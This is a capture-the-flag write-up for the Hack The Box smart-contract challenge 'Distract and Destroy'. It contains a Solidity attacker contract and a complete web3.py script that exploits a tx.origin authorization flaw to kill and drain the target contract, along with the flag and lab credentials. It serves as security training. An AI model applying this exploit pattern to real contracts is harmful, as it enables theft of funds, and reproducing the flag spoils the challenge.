# Distract and Destroy :  Proof of Concept

## Flag
`HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}`

## Environment
- Host: Parrot OS
- RPC: `http://154.57.164.68:39947/rpc` (chain ID `0x7a69`)
- Python: `web3==8.0.0`, `eth-account`, `py-solc-x==2.1.0`, `solc 0.8.13`
- Connection info (refreshed via `GET /restart`):
  - PrivateKey: `0x9e135207980c3d698d3d84ad36cd2a0e5e56e473f121413b655c7ff191b26553`
  - Address: `0x8a31f9e9C40Dc63bA1CE5fed3525830824c943cE`
  - TargetAddress: `0x1251bBf6F2A82dF9fc41A1981A9AfC4E26Af7AA6`

## Attacker contract
`Attacker.sol`:
```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface ICreature { function attack(uint256) external; }

contract Attacker {
    ICreature public target;
    constructor(address _target) { target = ICreature(_target); }
    function go() external { target.attack(1000); }
}
```

## Exploit script (web3.py)
Save as `solve.py` and run with `python3 solve.py`.

```python
from web3 import Web3
from eth_account import Account
from solcx import compile_source, set_solc_version

RPC = "http://154.57.164.68:39947/rpc"
PK  = "0x9e135207980c3d698d3d84ad36cd2a0e5e56e473f121413b655c7ff191b26553"
TARGET = Web3.to_checksum_address("0x1251bBf6F2A82dF9fc41A1981A9AfC4E26Af7AA6")

w3 = Web3(Web3.HTTPProvider(RPC))
acct = Account.from_key(PK)

set_solc_version('0.8.13')
src = open('Attacker.sol').read()
out = compile_source(src, output_values=['abi','bin'])
key = [k for k in out if 'Attacker' in k][0]
abi, bin_code = out[key]['abi'], out[key]['bin']

def send(data, to=None, value=0, gas=200000):
    tx = {
        'from': acct.address, 'data': data,
        'gas': gas, 'gasPrice': w3.eth.gas_price,
        'nonce': w3.eth.get_transaction_count(acct.address),
        'chainId': w3.eth.chain_id,
    }
    if to: tx['to'] = to
    if value: tx['value'] = value
    signed = acct.sign_transaction(tx)
    return w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction))

ATTACK_SEL = Web3.keccak(text='attack(uint256)')[:4].hex()

# 1. Lock aggro to the EOA (no damage; just state change)
send(ATTACK_SEL + '0'*64, to=TARGET, gas=100000)
print("aggro locked to EOA")

# 2. Deploy Attacker contract targeting Creature
ctor = w3.eth.contract(abi=abi, bytecode=bin_code).constructor(TARGET).build_transaction({'from': acct.address})['data']
rcpt = send(ctor, gas=500000)
attacker = rcpt.contractAddress
print(f"Attacker deployed at {attacker}")

# 3. Call go() from contract: msg.sender=contract, tx.origin=EOA -> damage applies
GO_SEL = Web3.keccak(text='go()')[:4].hex()
send('0x' + GO_SEL, to=attacker, gas=200000)
print("attack(1000) triggered from contract")

# 4. Verify lifePoints == 0
LP_SEL = Web3.keccak(text='lifePoints()')[:4].hex()
lp = int.from_bytes(w3.eth.call({'to': TARGET, 'data': LP_SEL}), 'big')
print(f"lifePoints = {lp}")
assert lp == 0, "lifePoints not zero"

# 5. Loot the contract as the EOA
LOOT_SEL = Web3.keccak(text='loot()')[:4].hex()
send(LOOT_SEL + '0'*0, to=TARGET, gas=100000)
bal = w3.eth.get_balance(TARGET)
print(f"Creature balance after loot = {bal}")
assert bal == 0, "contract not drained"
print("SOLVED :  fetch flag at GET /flag")
```

## Expected output
```
aggro locked to EOA
Attacker deployed at 0xC8d7815F1705c101144ffD8C7650FB3350130009
attack(1000) triggered from contract
lifePoints = 0
Creature balance after loot = 0
SOLVED :  fetch flag at GET /flag
```

## Retrieving the flag
```bash
curl -s http://154.57.164.68:39947/flag
# HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}
```

## Root cause (one-liner)
`Creature._isOffBalance()` authorizes damage based on `tx.origin != msg.sender`; calling `attack()` through an attacker contract makes `msg.sender` the contract while `tx.origin` stays the EOA, and pre-locking `aggro` to the EOA satisfies `aggro != msg.sender`, dealing full damage and enabling `loot()`.
